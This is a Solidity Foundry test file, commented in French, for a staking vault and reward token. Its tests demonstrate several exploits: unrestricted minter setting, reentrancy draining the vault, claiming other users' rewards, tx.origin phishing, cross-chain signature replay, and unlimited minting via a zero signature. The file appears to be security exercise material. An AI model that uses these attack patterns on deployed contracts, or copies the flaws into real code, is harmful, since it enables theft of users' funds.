// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, stdError} from "forge-std/Test.sol";
import {RewardToken, StakingVault} from "../src/RiukStake.sol";
import {AttaquantStake, AttaquantReward} from "../src/Attaquant.sol";

contract RiukStakeTest is Test {

    RewardToken public rewardToken;
    StakingVault public stakingVault;
    address public Alice = makeAddr("Alice");
    address public Bob = makeAddr("Bob");
    address public Attaker = makeAddr("Attaker");
    address public treasury;

    function setUp()  public {
        rewardToken = new RewardToken();
        stakingVault = new StakingVault(rewardToken);
    }

    function testAnyOneCanBeMinterRewardToken() public {

        //Alice un atacker set le minter du RewardToken
        vm.prank(Alice);
        rewardToken.setMinter(Alice);

        //Verifier que Alice est bien le minter
        assertEq(rewardToken.minter(), Alice, "Alice est le minter");

        //Alice mint des RWD
        vm.prank(Alice);
        rewardToken.mint(Alice, 100);

        //Verifier que Alice a bien recu les RWD
        assertEq(rewardToken.balanceOf(Alice), 100, "Le solde Alice");

    }

    function testReentranceAttackOnStakingVault() public {

        //Fund Alice et Bob
        hoax(Alice, 500 ether);
        stakingVault.stake{value: 5 ether}(15 days);

        hoax(Bob, 200 ether);
        stakingVault.stake{value: 5 ether}(30 days);

        hoax(Attaker, 1 ether);
        AttaquantStake attaquant = new AttaquantStake{value: 1 ether}(stakingVault);
        vm.prank(Attaker);
        attaquant.attaquer();

        //Verifier que le StakingVault est vide apres l'attaque
        assertEq(address(stakingVault).balance, 0, "Le solde du StakingVault");
        //Verifier que L'attacker a recu les fonds du StakingVault
        assertEq(Attaker.balance, 11 ether, "Le solde de l'attacker");

    }

    function testVolDeRecompenses() public {
        rewardToken.setMinter(address(stakingVault));
        hoax(Alice, 100 ether);
        stakingVault.stake{value: 10 ether}(0);
        vm.warp(block.timestamp + 10 days);

        vm.prank(Attaker);
        stakingVault.claim(Alice);

        assertGt(rewardToken.balanceOf(Attaker), 0);
        assertEq(rewardToken.balanceOf(Alice), 0);
        assertEq(stakingVault.pendingRewards(Alice), 0);
    }

    
    function testPhishingTxOrigin() public {

        AttaquantReward attaqueReward = new AttaquantReward(stakingVault);
        address admin = stakingVault.owner();
        vm.prank(admin, admin);
        attaqueReward.reclamerAirdrop();
        assertEq(stakingVault.rewardRate(), 1e30);
        
    }

    function testReplayEntreDeploiements() public {

        rewardToken.setMinter(address(stakingVault));
        (address signer, uint256 pk) = makeAddrAndKey("signer");
        address admin = stakingVault.owner();
        vm.prank(admin);
        stakingVault.setSigner(signer);

        vm.chainId(42161);                       // 2e déploiement simulé sur Arbitrum
        vm.startPrank(admin);
        RewardToken reward = new RewardToken();
        StakingVault vault = new StakingVault(reward);
        reward.setMinter(address(vault));
        vault.setSigner(signer);
        vm.stopPrank();

        bytes32 h = keccak256(abi.encodePacked(Attaker, uint256(100 ether)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, h);

        vm.startPrank(Attaker);
        stakingVault.claimBonus(100 ether, v, r, s);
        vault.claimBonus(100 ether, v, r, s);   // même signature acceptée
        vm.stopPrank();

        assertEq(rewardToken.balanceOf(Attaker), 100 ether);
        assertEq(reward.balanceOf(Attaker), 100 ether);
    }

    function testMintIlimiteSignZero() public {
        vm.prank(Attaker);
        rewardToken.setMinter(address(stakingVault));
        vm.prank(Attaker);
        stakingVault.claimBonus(1_000_000_000 ether, 27, bytes32(0), bytes32(0));
        assertEq(rewardToken.balanceOf(Attaker), 1_000_000_000 ether);
    }

}